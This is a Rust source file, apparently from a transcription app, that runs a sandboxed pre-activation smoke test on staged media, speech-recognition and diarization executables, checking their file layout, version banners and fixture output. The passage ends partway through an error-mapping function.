//! The managed-install compatibility smoke (P13, ADR 0023 §3 steps 1-2).
//!
//! It runs a staged, unactivated runtime's executables before anything is
//! published or selected. Every executable runs by its explicit absolute path
//! inside the private stage, through the [`ProcessSupervisor`], never through a
//! shell, in its own folder (as every provider runs since #469); the
//! fixture workspaces are in a private smoke directory created inside the
//! same stage. The digest-bound [`ReviewedCompatibilityPolicy`]
//! sets the stream bound, the generated-file bounds, the deadlines and the
//! audio format.
//!
//! The checks, in order, each stopping the smoke at its first failure:
//!
//! 1. **Layout.** Every candidate's runtime still holds exactly its reviewed
//!    files, bytes and modes. Each executable the smoke will run is reviewed
//!    as executable and is in the host's native executable format; the model
//!    file is present.
//! 2. **Banner.** `ffmpeg -version` and `ffprobe -version` must print the
//!    policy's reviewed build prefix on their first line; `whisper-cli --help`
//!    must exit successfully (whisper.cpp prints no version banner, and its
//!    executable's SHA-256 is already bound by the review). The optional
//!    components' executables, `deno --version` and `yt-dlp --ignore-config
//!    --no-plugin-dirs --version`, must print their reviewed banners; they run
//!    with the private smoke directory as their temporary folder (the
//!    one-file yt-dlp unpacks itself there and must remove what it unpacked,
//!    or the recheck fails). Each run is bounded by the policy's stream limit
//!    and media deadline.
//!    The speaker-diarization tool of the optional `speakers` group has no
//!    banner of its own to read (it prints usage on standard error), so its
//!    banner check is a run: the tool hears a three-second tone from the smoke
//!    directory with both staged models and must exit successfully and print
//!    its configuration line first, which proves the tool starts, finds ONNX
//!    Runtime beside itself and parses both model paths.
//! 3. **Media fixture.** The existing [`FixtureMediaToolVerifier`] runs the
//!    reviewed F01 checks through the staged `FFmpeg` and `FFprobe`, within the
//!    media deadline; it already bounds the generated audio by the policy.
//! 4. **Speech fixture.** The existing [`FixtureAsrVerifier`] transcribes the
//!    reviewed speech fixture through whisper.cpp and the model, within the
//!    inference deadline and with the transcript file bounded by the policy.
//! 5. **Recheck.** The smoke directory must be empty (it is then removed) and
//!    every runtime must still match its review, so a provider that wrote into
//!    its own installation (its working directory included) fails.
//!
//! A component that needs another uses the staged one when it is among the
//! candidates, and otherwise an already selected provider from
//! [`SmokeCompanions`]; companions are not smoked again here, because they
//! passed their own verification when they were selected.
//!
//! The smoke never publishes, selects or removes anything: cleanup of a failed
//! candidate belongs to [`vsift_application::smoke_before_activation`].

use std::{
    ffi::OsString,
    io::{self, Read, Write},
    num::{NonZeroU16, NonZeroUsize},
    path::{Path, PathBuf},
    time::Duration,
};

use CompatibilitySmokeCheck as Check;
use CompatibilitySmokeFailureReason as Reason;
use vsift_application::{
    AsrFailureReason, CompatibilitySmoke, CompatibilitySmokeCheck, CompatibilitySmokeFailure,
    CompatibilitySmokeFailureReason, CompatibilitySmokeVerdict, LocalAsrVerification,
    LocalAsrVerificationFailure, LocalAsrVerifier, MediaToolFailure, MediaToolVerification,
    MediaToolVerifier, RecognizerIdentity, ReviewedCompatibilityPolicy, SpeechRecognitionError,
};
use vsift_domain::{ManagedComponent, ReviewedAsrModel, SharedLibraryName, SpeakerCount};

use crate::{
    ExecutableResolutionError, FixtureAsrVerifier, FixtureMediaToolVerifier, HostIsolation,
    ManagedRuntimeRole, MediaProviderConformance, ProcessCancellation, ProcessError,
    ProcessRequest, ProcessSupervisor, ProcessWorkingDirectory, SherpaOnnxDiarizer,
    StagedManagedCandidate, SupervisorPolicy, TerminationReason, TrustedExecutable, WhisperCli,
    WhisperOutputLimits, managed_artifact_store::RuntimeFault,
    onnx_runtime_environment::without_onnx_usage_data, run_within_budget,
};

/// Bytes read from an executable to identify its format and machine.
const EXECUTABLE_HEADER_BYTES: u64 = 4096;
/// Recognizer threads for the speech fixture; the fixture is a few seconds of
/// speech, so more threads only add contention on a small host.
const MAX_SMOKE_THREADS: usize = 4;
/// Most architectures a universal Mach-O header may list before it is treated
/// as something else (a Java class file shares its magic number).
const MAX_FAT_ARCHITECTURES: u32 = 16;

/// Providers already selected on this machine that a smoke may use when the
/// candidates do not include them: media tools to decode the speech fixture,
/// a recognizer to exercise a staged model, or a model for a staged recognizer.
#[derive(Clone, Debug, Default)]
pub struct SmokeCompanions {
    /// Selected `FFmpeg` and `FFprobe`, when the media tools are not staged.
    pub media: Option<MediaProviderConformance>,
    /// Selected whisper.cpp executable, when it is not staged.
    pub whisper: Option<TrustedExecutable>,
    /// Selected model file, when it is not staged.
    pub model: Option<PathBuf>,
    /// Selected speaker-diarization tool, when it is not staged.
    pub diarizer: Option<TrustedExecutable>,
    /// Selected segmentation and embedding models, when they are not staged.
    pub speaker_models: Option<(PathBuf, PathBuf)>,
}

/// Everything the media fixture check needs.
#[derive(Clone, Debug)]
pub struct MediaSmokeRequest {
    /// The media tools under test, by explicit path.
    pub tools: MediaProviderConformance,
    /// The private smoke directory; the verifier makes its own workspace in it.
    pub workspace_parent: PathBuf,
    /// The digest-bound compatibility policy.
    pub policy: ReviewedCompatibilityPolicy,
    /// Host isolation for every provider run.
    pub host_isolation: HostIsolation,
    /// Cancelled when the check's budget ends.
    pub cancellation: ProcessCancellation,
}

/// Everything the speech fixture check needs.
#[derive(Clone, Debug)]
pub struct SpeechSmokeRequest {
    /// Media tools that decode the fixture's speech.
    pub tools: MediaProviderConformance,
    /// The private smoke directory; the verifier makes its own workspace in it.
    pub workspace_parent: PathBuf,
    /// The recognizer and model under test, bounded by the policy.
    pub whisper: WhisperCli,
    /// The recognizer identity read from the files before the run.
    pub expected: RecognizerIdentity,
    /// Host isolation for every provider run.
    pub host_isolation: HostIsolation,
    /// Cancelled when the check's budget ends.
    pub cancellation: ProcessCancellation,
}

/// Builds the fixture verifiers the smoke runs.
///
/// Production uses [`ReviewedFixtureVerifiers`], the same verifiers `setup
/// check` and every media or recognition preflight use. Tests substitute
/// verifiers with fixed verdicts to exercise the smoke's own steps around them.
pub trait SmokeFixtureVerifiers: Send + Sync {
    /// Media fixture verifier.
    type Media: MediaToolVerifier;
    /// Speech fixture verifier.
    type Speech: LocalAsrVerifier;

    /// A verifier for the media fixture check.
    fn media(&self, request: MediaSmokeRequest) -> Self::Media;

    /// A verifier for the speech fixture check.
    fn speech(&self, request: SpeechSmokeRequest) -> Self::Speech;
}

/// The reviewed fixture verifiers: [`FixtureMediaToolVerifier`] and
/// [`FixtureAsrVerifier`].
#[derive(Clone, Copy, Debug, Default)]
pub struct ReviewedFixtureVerifiers;

impl SmokeFixtureVerifiers for ReviewedFixtureVerifiers {
    type Media = FixtureMediaToolVerifier;
    type Speech = FixtureAsrVerifier;

    fn media(&self, request: MediaSmokeRequest) -> Self::Media {
        FixtureMediaToolVerifier::new(
            request.tools,
            request.host_isolation,
            request.workspace_parent,
            request.policy,
            request.cancellation,
        )
    }

    fn speech(&self, request: SpeechSmokeRequest) -> Self::Speech {
        FixtureAsrVerifier::new(
            request.tools,
            request.host_isolation,
            request.workspace_parent,
            request.whisper,
            request.expected,
            request.cancellation,
        )
    }
}

/// The production compatibility smoke over [`StagedManagedCandidate`]s.
pub struct StagedCompatibilitySmoke<V> {
    policy: ReviewedCompatibilityPolicy,
    host_isolation: HostIsolation,
    companions: SmokeCompanions,
    verifiers: V,
    cancellation: ProcessCancellation,
}

impl<V> StagedCompatibilitySmoke<V> {
    /// Creates a smoke bound to the accepted plan's compatibility `policy`.
    ///
    /// Cancelling `cancellation` stops the running provider and fails the
    /// smoke as cancelled.
    #[must_use]
    pub const fn new(
        policy: ReviewedCompatibilityPolicy,
        host_isolation: HostIsolation,
        companions: SmokeCompanions,
        verifiers: V,
        cancellation: ProcessCancellation,
    ) -> Self {
        Self {
            policy,
            host_isolation,
            companions,
            verifiers,
            cancellation,
        }
    }
}

impl<V: SmokeFixtureVerifiers> CompatibilitySmoke<StagedManagedCandidate>
    for StagedCompatibilitySmoke<V>
{
    async fn smoke(&self, candidates: &[StagedManagedCandidate]) -> CompatibilitySmokeVerdict {
        match self.run(candidates).await {
            Ok(()) => CompatibilitySmokeVerdict::Passed,
            Err(failure) => CompatibilitySmokeVerdict::Failed(failure),
        }
    }
}

/// One executable the banner step runs, and what it must print.
struct BannerProbe {
    executable: TrustedExecutable,
    arguments: Vec<OsString>,
    expected_prefix: Option<String>,
    environment: BannerEnvironment,
}

/// The environment a banner run gets beyond the supervisor's empty one.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
enum BannerEnvironment {
    /// Nothing: the core tools need no variable to print their banner.
    Empty,
    /// The private smoke directory as the temporary folder, and the fixed
    /// variables of an optional component: `YTDLP_NO_PLUGINS` for yt-dlp,
    /// no update check and no colour for Deno. ONNX Runtime's usage data is
    /// switched off for all of them. On Windows, `SystemRoot` too.
    Optional(&'static [(&'static str, &'static str)]),
}

/// One optional component's executable, the arguments that print its
/// version and the fixed variables it runs with.
type OptionalBanner = (
    ManagedComponent,
    ManagedRuntimeRole,
    &'static [&'static str],
    &'static [(&'static str, &'static str)],
);

/// The optional components' banner runs (ADR 0028 section 4, ADR 0032).
const OPTIONAL_BANNERS: [OptionalBanner; 3] = [
    (
        ManagedComponent::JsRuntimeDeno,
        ManagedRuntimeRole::Deno,
        &["--version"],
        &[("DENO_NO_UPDATE_CHECK", "1"), ("NO_COLOR", "1")],
    ),
    (
        ManagedComponent::YtDlp,
        ManagedRuntimeRole::YtDlp,
        &["--ignore-config", "--no-plugin-dirs", "--version"],
        &[("YTDLP_NO_PLUGINS", "1")],
    ),
    // The runner has no version flag: `describe` hashes its runtime library
    // and models beside it, names the build in one JSON line and reads no
    // environment, so a library, model or layout that does not load shows
    // here, before the version is published.
    (
        ManagedComponent::OcrRunner,
        ManagedRuntimeRole::OcrRunner,
        &["describe"],
        &[],
    ),
];

/// What the resolved candidates and companions ask the smoke to run.
struct SmokePlan {
    banners: Vec<BannerProbe>,
    media: Option<MediaProviderConformance>,
    media_fixture: bool,
    speech: Option<(TrustedExecutable, PathBuf)>,
    speakers: Option<SpeakerProbe>,
}

/// The diarization tool and the two models its banner run loads.
struct SpeakerProbe {
    diarizer: TrustedExecutable,
    segmentation: PathBuf,
    embedding: PathBuf,
    expected_prefix: String,
}

/// The tone the diarization tool hears: 16 kHz mono 16-bit PCM, three seconds.
const SPEAKER_FIXTURE_SECONDS: u32 = 3;
const SPEAKER_FIXTURE_RATE: u32 = 16_000;
/// The tone's file in the private smoke directory; removed after the run.
const SPEAKER_FIXTURE_FILE: &str = "speaker-fixture.wav";

/// A three-second triangle tone (36 samples a period, about 444 Hz, at under a
/// third of full scale) as a canonical 44-byte-header WAV file. It holds no
/// speech: the check is that the tool starts and loads its models, which the
/// evaluation's own flat-folder run did on the same kind of file on all three
/// systems (ADR 0031).
fn speaker_tone_wave() -> Vec<u8> {
    let samples = SPEAKER_FIXTURE_RATE * SPEAKER_FIXTURE_SECONDS;
    let data_bytes = samples * 2;
    let mut bytes = Vec::with_capacity(usize::try_from(data_bytes).unwrap_or(0) + 44);
    bytes.extend_from_slice(b"RIFF");
    bytes.extend_from_slice(&(36 + data_bytes).to_le_bytes());
    bytes.extend_from_slice(b"WAVEfmt ");
    bytes.extend_from_slice(&16_u32.to_le_bytes());
    bytes.extend_from_slice(&1_u16.to_le_bytes());
    bytes.extend_from_slice(&1_u16.to_le_bytes());
    bytes.extend_from_slice(&SPEAKER_FIXTURE_RATE.to_le_bytes());
    bytes.extend_from_slice(&(SPEAKER_FIXTURE_RATE * 2).to_le_bytes());
    bytes.extend_from_slice(&2_u16.to_le_bytes());
    bytes.extend_from_slice(&16_u16.to_le_bytes());
    bytes.extend_from_slice(b"data");
    bytes.extend_from_slice(&data_bytes.to_le_bytes());
    for index in 0..samples {
        let phase = i32::try_from(index % 36).unwrap_or(0);
        let ramp = if phase < 18 { phase } else { 36 - phase };
        let sample = i16::try_from((ramp - 9) * 1_000).unwrap_or(0);
        bytes.extend_from_slice(&sample.to_le_bytes());
    }
    bytes
}

const fn failure(check: Check, reason: Reason) -> CompatibilitySmokeFailure {
    CompatibilitySmokeFailure { check, reason }
}

impl<V: SmokeFixtureVerifiers> StagedCompatibilitySmoke<V> {
    async fn run(
        &self,
        candidates: &[StagedManagedCandidate],
    ) -> Result<(), CompatibilitySmokeFailure> {
        let Some(first) = candidates.first() else {
            return Err(failure(Check::Layout, Reason::InvalidRequest));
        };
        if candidates.iter().enumerate().any(|(index, candidate)| {
            candidates[index + 1..]
                .iter()
                .any(|other| other.component() == candidate.component())
        }) {
            return Err(failure(Check::Layout, Reason::InvalidRequest));
        }
        if self.cancellation.is_cancelled() {
            return Err(failure(Check::Layout, Reason::Cancelled));
        }
        for candidate in candidates {
            candidate
                .inspect_runtime()
                .map_err(|fault| failure(Check::Layout, fault_reason(fault)))?;
        }
        let plan = self.resolve(candidates)?;
        let (smoke_directory, smoke_path) = first
            .create_smoke_directory()
            .map_err(|_| failure(Check::Layout, Reason::Preparation))?;
        let checks = self.run_checks(&plan, &smoke_path).await;
        let removal = first.remove_smoke_directory(smoke_directory);
        checks?;
        removal.map_err(|_| failure(Check::Recheck, Reason::UnexpectedExtraFile))?;
        for candidate in candidates {
            candidate
                .inspect_runtime()
                .map_err(|fault| failure(Check::Recheck, fault_reason(fault)))?;
        }
        Ok(())
    }

    fn resolve(
        &self,
        candidates: &[StagedManagedCandidate],
    ) -> Result<SmokePlan, CompatibilitySmokeFailure> {
        let staged = |component| {
            candidates
                .iter()
                .find(|candidate| candidate.component() == component)
        };
        let media_candidate = staged(ManagedComponent::MediaTools);
        let whisper_candidate = staged(ManagedComponent::WhisperCli);
        // The core model, or the optional `speech_small` group's model when
        // that group installs as its own part: either is smoked with the
        // whisper.cpp of this part or the one already selected.
        let model_candidate = staged(ManagedComponent::WhisperModel)
            .or_else(|| staged(ManagedComponent::WhisperModelSmall));
        let speech_needed = whisper_candidate.is_some() || model_candidate.is_some();
        let mut banners = Vec::new();

        let media = if let Some(candidate) = media_candidate {
            let ffmpeg = staged_executable(candidate, ManagedRuntimeRole::Ffmpeg)?;
            let ffprobe = staged_executable(candidate, ManagedRuntimeRole::Ffprobe)?;
            banners.push(BannerProbe {
                executable: ffmpeg.clone(),
                arguments: vec![OsString::from("-version")],
                expected_prefix: Some(self.policy.expected_ffmpeg_version.clone()),
                environment: BannerEnvironment::Empty,
            });
            banners.push(BannerProbe {
                executable: ffprobe.clone(),
                arguments: vec![OsString::from("-version")],
                expected_prefix: Some(self.policy.expected_ffprobe_version.clone()),
                environment: BannerEnvironment::Empty,
            });
            Some(MediaProviderConformance::r0(ffmpeg, ffprobe))
        } else if speech_needed {
            Some(
                self.companions
                    .media
                    .clone()
                    .ok_or(failure(Check::Layout, Reason::MissingExecutable))?,
            )
        } else {
            None
        };

        let speech = if speech_needed {
            let whisper = if let Some(candidate) = whisper_candidate {
                let whisper = staged_executable(candidate, ManagedRuntimeRole::WhisperCli)?;
                banners.push(BannerProbe {
                    executable: whisper.clone(),
                    arguments: vec![OsString::from("--help")],
                    expected_prefix: None,
                    environment: BannerEnvironment::Empty,
                });
                whisper
            } else {
                self.companions
                    .whisper
                    .clone()
                    .ok_or(failure(Check::Layout, Reason::MissingExecutable))?
            };
            let model = if let Some(candidate) = model_candidate {
                staged_model(candidate, ManagedRuntimeRole::SpeechModel)?
            } else {
                self.companions
                    .model
                    .clone()
                    .ok_or(failure(Check::Layout, Reason::MissingExecutable))?
            };
            Some((whisper, model))
        } else {
            None
        };

        for (component, role, arguments, variables) in OPTIONAL_BANNERS {
            if let Some(candidate) = staged(component) {
                let executable = staged_executable(candidate, role)?;
                // A catalogue without the banner is refused before any
                // plan exists; reaching here without one is not the
                // candidate's fault.
                let prefix = self
                    .policy
                    .optional_banner(component)
                    .filter(|prefix| !prefix.is_empty())
                    .ok_or(failure(Check::Layout, Reason::Preparation))?;
                banners.push(BannerProbe {
                    executable,
                    arguments: arguments.iter().map(OsString::from).collect(),
                    expected_prefix: Some(prefix.to_owned()),
                    environment: BannerEnvironment::Optional(variables),
                });
            }
        }

        let speakers = self.resolve_speakers(candidates)?;

        Ok(SmokePlan {
            banners,
            media,
            media_fixture: media_candidate.is_some(),
            speech,
            speakers,
        })
    }

    /// The speaker-diarization run, when any of the group's three components
    /// is staged: each one that is not comes from the companions (selected
    /// earlier), and one that is in neither makes the smoke refuse.
    fn resolve_speakers(
        &self,
        candidates: &[StagedManagedCandidate],
    ) -> Result<Option<SpeakerProbe>, CompatibilitySmokeFailure> {
        let staged = |component| {
            candidates
                .iter()
                .find(|candidate| candidate.component() == component)
        };
        let tool = staged(ManagedComponent::SpeakerDiarizer);
        let segmentation = staged(ManagedComponent::SpeakerSegmentationModel);
        let embedding = staged(ManagedComponent::SpeakerEmbeddingModel);
        if tool.is_none() && segmentation.is_none() && embedding.is_none() {
            return Ok(None);
        }
        let missing = || failure(Check::Layout, Reason::MissingExecutable);
        let companion_models = self.companions.speaker_models.clone();
        let diarizer = match tool {
            Some(candidate) => staged_executable(candidate, ManagedRuntimeRole::SpeakerDiarizer)?,
            None => self.companions.diarizer.clone().ok_or_else(missing)?,
        };
        let segmentation = match segmentation {
            Some(candidate) => {
                staged_model(candidate, ManagedRuntimeRole::SpeakerSegmentationModel)?
            }
            None => companion_models
                .clone()
                .map(|(segmentation, _)| segmentation)
                .ok_or_else(missing)?,
        };
        let embedding = match embedding {
            Some(candidate) => staged_model(candidate, ManagedRuntimeRole::SpeakerEmbeddingModel)?,
            None => companion_models
                .map(|(_, embedding)| embedding)
                .ok_or_else(missing)?,
        };
        let expected_prefix = self
            .policy
            .optional_banner(ManagedComponent::SpeakerDiarizer)
            .filter(|prefix| !prefix.is_empty())
            .ok_or(failure(Check::Layout, Reason::Preparation))?
            .to_owned();
        Ok(Some(SpeakerProbe {
            diarizer,
            segmentation,
            embedding,
            expected_prefix,
        }))
    }

    async fn run_checks(
        &self,
        plan: &SmokePlan,
        smoke_path: &Path,
    ) -> Result<(), CompatibilitySmokeFailure> {
        for probe in &plan.banners {
            self.banner(probe, smoke_path)
                .await
                .map_err(|reason| failure(Check::Banner, reason))?;
        }
        if let Some(probe) = &plan.speakers {
            self.speaker_banner(probe, smoke_path)
                .await
                .map_err(|reason| failure(Check::Banner, reason))?;
        }
        if plan.media_fixture
            && let Some(tools) = &plan.media
        {
            self.media_fixture(tools, smoke_path)
                .await
                .map_err(|reason| failure(Check::MediaFixture, reason))?;
        }
        if let (Some((whisper, model)), Some(tools)) = (&plan.speech, &plan.media) {
            self.speech_fixture(tools, whisper, model, smoke_path)
                .await
                .map_err(|reason| failure(Check::SpeechFixture, reason))?;
        }
        Ok(())
    }

    async fn banner(&self, probe: &BannerProbe, smoke_path: &Path) -> Result<(), Reason> {
        let limit = NonZeroUsize::new(self.policy.stream_limit_bytes).ok_or(Reason::Preparation)?;
        let supervisor = ProcessSupervisor::new(
            SupervisorPolicy::default().with_stream_limits(limit, limit),
            self.host_isolation,
        );
        let working = ProcessWorkingDirectory::of_executable(&probe.executable)
            .map_err(|_| Reason::Preparation)?;
        let request = ProcessRequest::new(
            probe.executable.clone(),
            working,
            Duration::from_secs(self.policy.media_deadline_seconds),
        )
        .map_err(|_| Reason::Preparation)?
        .with_arguments(probe.arguments.iter().cloned());
        let request = match probe.environment {
            BannerEnvironment::Empty => request,
            BannerEnvironment::Optional(variables) => {
                // For every optional component, not only the two that hold ONNX
                // Runtime today, so that a later one cannot be left out. The
                // others do not know the variable.
                let mut request =
                    without_onnx_usage_data(request).map_err(|_| Reason::Preparation)?;
                for name in ["TMPDIR", "TEMP", "TMP"] {
                    request = request
                        .with_environment(name, smoke_path.as_os_str())
                        .map_err(|_| Reason::Preparation)?;
                }
                for (name, value) in variables {
                    request = request
                        .with_environment(*name, *value)
                        .map_err(|_| Reason::Preparation)?;
                }
                // As the page fetch and `setup check` run yt-dlp: a one-file
                // Python build on Windows needs the system folder's variable
                // to start. It is a folder name, not personal data.
                #[cfg(windows)]
                if let Some(system_root) = std::env::var_os("SystemRoot") {
                    request = request
                        .with_environment("SystemRoot", system_root)
                        .map_err(|_| Reason::Preparation)?;
                }
                request
            }
        };
        let outcome = supervisor
            .run(request, self.cancellation.child())
            .await
            .map_err(|error| spawn_reason(&error))?;
        match outcome.termination {
            TerminationReason::Exited if outcome.status.success() => {}
            // A program the loader could not start says so in its own error
            // output; only the library's validated file name is taken from it.
            TerminationReason::Exited => {
                return Err(missing_shared_library(&outcome.stderr.bytes)
                    .map_or(Reason::ProviderFailed, Reason::MissingSharedLibrary));
            }
            TerminationReason::Deadline => return Err(Reason::DeadlineExceeded),
            TerminationReason::OutputLimit(_) => return Err(Reason::OutputOverBound),
            TerminationReason::Cancelled => return Err(Reason::Cancelled),
        }
        if let Some(expected) = &probe.expected_prefix
            && !first_line(&outcome.stdout.bytes).starts_with(expected.as_str())
        {
            return Err(Reason::BannerMismatch);
        }
        Ok(())
    }

    /// The diarization tool's banner run: it hears the tone with both models,
    /// through the same closed argument list as a real run, and must exit
    /// successfully and print its configuration line first. The tone is
    /// removed afterwards, whatever the outcome, so the smoke directory ends
    /// empty.
    async fn speaker_banner(&self, probe: &SpeakerProbe, smoke_path: &Path) -> Result<(), Reason> {
        let wave = smoke_path.join(SPEAKER_FIXTURE_FILE);
        std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&wave)
            .and_then(|mut file| file.write_all(&speaker_tone_wave()))
            .map_err(|_| Reason::Preparation)?;
        let outcome = self.speaker_run(probe, &wave, smoke_path).await;
        let removed = std::fs::remove_file(&wave);
        outcome?;
        removed.map_err(|_| Reason::UnexpectedExtraFile)
    }

    async fn speaker_run(
        &self,
        probe: &SpeakerProbe,
        wave: &Path,
        smoke_path: &Path,
    ) -> Result<(), Reason> {
        let diarizer = SherpaOnnxDiarizer::new(
            probe.diarizer.clone(),
            &probe.segmentation,
            &probe.embedding,
            smoke_threads(),
            self.host_isolation,
        )
        .map_err(|_| Reason::MissingExecutable)?;
        let banner = BannerProbe {
            executable: probe.diarizer.clone(),
            arguments: diarizer.argv(wave, SpeakerCount::Automatic),
            expected_prefix: Some(probe.expected_prefix.clone()),
            environment: BannerEnvironment::Optional(&[]),
        };
        self.banner(&banner, smoke_path).await
    }

    async fn media_fixture(
        &self,
        tools: &MediaProviderConformance,
        smoke_path: &Path,
    ) -> Result<(), Reason> {
        let cancellation = self.cancellation.child();
        let verifier = self.verifiers.media(MediaSmokeRequest {
            tools: tools.clone(),
            workspace_parent: smoke_path.to_path_buf(),
            policy: self.policy.clone(),
            host_isolation: self.host_isolation,
            cancellation: cancellation.clone(),
        });
        // The policy's media deadline bounds the whole fixture check, which is
        // stricter than bounding each of its provider runs.
        let budget = Duration::from_secs(self.policy.media_deadline_seconds);
        match run_within_budget(budget, &cancellation, verifier.verify()).await {
            None => Err(Reason::DeadlineExceeded),
            Some(MediaToolVerification::Verified) => Ok(()),
            Some(MediaToolVerification::Failed { failure, .. }) => Err(media_reason(failure)),
        }
    }

    async fn speech_fixture(
        &self,
        tools: &MediaProviderConformance,
        whisper: &TrustedExecutable,
        model: &Path,
        smoke_path: &Path,
    ) -> Result<(), Reason> {
        let cli = WhisperCli::new(whisper.clone(), model, smoke_threads(), self.host_isolation)
            .map_err(|_| Reason::MissingExecutable)?
            .with_output_limits(WhisperOutputLimits {
                max_bytes: self.policy.transcript_file_limit_bytes,
                ..WhisperOutputLimits::R0
            });
        let expected = cli
            .recognizer_identity()
            .await
            .map_err(|error| match error {
                SpeechRecognitionError::ModelUnavailable => Reason::ChangedContent,
                _ => Reason::ProviderFailed,
            })?;
        // The reviewed deadline is set for `base`; the larger model gets it
        // scaled by its pace, the per-chunk deadline's rule.
        let reference = ReviewedAsrModel::Base.pace();
        let deadline = expected.model.profile().reviewed().map_or(
            self.policy.inference_deadline_seconds,
            |model| {
                model
                    .pace()
                    .scale(self.policy.inference_deadline_seconds, reference)
            },
        );
        let cancellation = self.cancellation.child();
        let verifier = self.verifiers.speech(SpeechSmokeRequest {
            tools: tools.clone(),
            workspace_parent: smoke_path.to_path_buf(),
            whisper: cli,
            expected,
            host_isolation: self.host_isolation,
            cancellation: cancellation.clone(),
        });
        let budget = Duration::from_secs(deadline);
        match run_within_budget(budget, &cancellation, verifier.verify()).await {
            None => Err(Reason::DeadlineExceeded),
            Some(LocalAsrVerification::Verified) => Ok(()),
            Some(LocalAsrVerification::Failed(failure)) => Err(speech_reason(failure)),
        }
    }
}

/// Opens the staged executable playing `role`, checks it may run here, and
/// returns it by its explicit path inside the stage.
fn staged_executable(
    candidate: &StagedManagedCandidate,
    role: ManagedRuntimeRole,
) -> Result<TrustedExecutable, CompatibilitySmokeFailure> {
    let layout = |reason| failure(Check::Layout, reason);
    let name = candidate
        .role_file(role)
        .ok_or(layout(Reason::MissingExecutable))?;
    let mut opened = candidate
        .open_role_file(name)
        .map_err(|fault| layout(fault_reason(fault)))?;
    if !opened.executable {
        return Err(layout(Reason::NotExecutable));
    }
    match read_executable_format(&mut opened.file) {
        Ok(ExecutableFormat::Native) => {}
        Ok(ExecutableFormat::Foreign) => return Err(layout(Reason::WrongArchitecture)),
        Ok(ExecutableFormat::Unrecognised) => return Err(layout(Reason::NotExecutable)),
        Err(_) => return Err(layout(Reason::ChangedContent)),
    }
    TrustedExecutable::managed(&opened.path).map_err(|error| {
        layout(match error {
            ExecutableResolutionError::NotFound => Reason::MissingExecutable,
            _ => Reason::ChangedContent,
        })
    })
}

/// The staged model's explicit path for `role`, after a full recheck of its bytes.
fn staged_model(
    candidate: &StagedManagedCandidate,
    role: ManagedRuntimeRole,
) -> Result<PathBuf, CompatibilitySmokeFailure> {
    let layout = |reason| failure(Check::Layout, reason);
    let name = candidate
        .role_file(role)
        .ok_or(layout(Reason::MissingExecutable))?;
    candidate
        .open_role_file(name)
        .map(|opened| opened.path)
        .map_err(|fault| layout(fault_reason(fault)))
}

const fn fault_reason(fault: RuntimeFault) -> Reason {
    match fault {
        RuntimeFault::ExtraEntry => Reason::UnexpectedExtraFile,
        RuntimeFault::Missing => Reason::MissingExecutable,
        RuntimeFault::Ownership | RuntimeFault::Changed => Reason::ChangedContent,
        RuntimeFault::Io => Reason::Preparation,
    }
}

/// Maps a supervisor failure before or around the spawn.
fn spawn_reason(error: &ProcessError) -> Reason {
    match error {
        ProcessError::Spawn(error) => match error.kind() {
            io::ErrorKind::NotFound => Reason::MissingExecutable,
            io::ErrorKind::PermissionDenied => Reason::NotExecutable,
            _ if is_executable_format_error(error) => Reason::WrongArchitecture,
            _ => Reason::ProviderFailed,
        },
        ProcessError::CancelledBeforeSpawn | ProcessError::CancelledDuringStart => {
            Reason::Cancelled
        }
        ProcessError::IsolationUnavailable | ProcessError::DeadlineOutOfRange => {
            Reason::Preparation
        }
        ProcessError::StartTaskFailed
        | ProcessError::PipeUnavailable(_)
        | ProcessError::StreamRead(..)
        | ProcessError::OutputTaskFailed
        | ProcessError::Wait(_)
        | ProcessError::Terminate(_)
        | ProcessError::ReapDeadlineExceeded => Reason::ProviderFailed,
    }
}

/// Whether the operating system refused an executable's format (`ENOEXEC`
/// on Unix, `ERROR_BAD_EXE_FORMAT` on Windows). The layout step's header
/// check normally reports this first; this covers what it cannot see.
#[cfg(unix)]
fn is_executable_format_error(error: &io::Error) -> bool {
    error.raw_os_error() == Some(rustix::io::Errno::NOEXEC.raw_os_error())
}

/// See the Unix variant.
#[cfg(windows)]
fn is_executable_format_error(error: &io::Error) -> bool {
    const ERROR_BAD_EXE_FORMAT: i32 = 193;
    error.raw_os_error() == Some(ERROR_BAD_EXE_FORMAT)
}

/// See the Unix variant.
#[cfg(not(any(unix, windows)))]
fn is_executable_format_error(_error: &io::Error) -> bool {
    false
}

/// The words the GNU dynamic loader prints, on the program's own standard
/// error, when a shared library the program needs is not installed:
/// `<program>: error while loading shared libraries: <name>: cannot open
/// shared object file: No such file or directory`.
const LOADER_MARKER: &str = "error while loading shared libraries: ";
const LOADER_CANNOT_OPEN: &str = ": cannot open shared object file";

/// The shared library a program's error output says the loader could not
/// find (#256), or `None`.
///
/// The output is untrusted text: the program is the user's tool or a reviewed
/// archive's, and either may print anything. Only the first line holding the
/// loader's marker is read, only the text between the marker and the fixed
/// ending is considered, and only a name that [`SharedLibraryName::parse`]
/// accepts (a plain library file name: no path, space or punctuation a shell
/// or terminal acts on) is returned. Nothing else of the output is kept.
fn missing_shared_library(standard_error: &[u8]) -> Option<SharedLibraryName> {
    let text = String::from_utf8_lossy(standard_error);
    let after_marker = text
        .lines()
        .find_map(|line| line.split_once(LOADER_MARKER).map(|(_, after)| after))?;
    let (name, _) = after_marker.split_once(LOADER_CANNOT_OPEN)?;
    SharedLibraryName::parse(name)
}

const fn media_reason(failure: MediaToolFailure) -> Reason {
    match failure {
        MediaToolFailure::FixtureIntegrity | MediaToolFailure::Workspace => Reason::Preparation,
        MediaToolFailure::ProcessFailure | MediaToolFailure::ProviderRejected => {
            Reason::ProviderFailed
        }
        MediaToolFailure::Deadline => Reason::DeadlineExceeded,
        MediaToolFailure::OutputLimit => Reason::OutputOverBound,
        MediaToolFailure::UnexpectedResult => Reason::FixtureMismatch,
        MediaToolFailure::Cancelled => Reason::Cancelled,
    }
}

const fn speech_reason(failure: LocalAsrVerificationFailure) -> Reason {
    match failure {
        LocalAsrVerificationFailure::FixtureIntegrity | LocalAsrVerificationFailure::Workspace => {
            Reason::Preparation
        }
        LocalAsrVerificationFailure::FixtureMedia => Reason::ProviderFailed,
        LocalAsrVerificationFailure::UnexpectedTranscript => Reason::FixtureMismatch,
        LocalAsrVerificationFailure::Transcription(failure) => match failure.reason {
            AsrFailureReason::Cancelled => Reason::Cancelled,
            AsrFailureReason::Deadline => Reason::DeadlineExceeded,
            AsrFailureReason::ResourceLimit => Reason::OutputOverBound,
            AsrFailureReason::ModelChanged
            | AsrFailureReason::ModelUnavailable
            | AsrFailureReason::UnpinnedModel => Reason::ChangedContent,
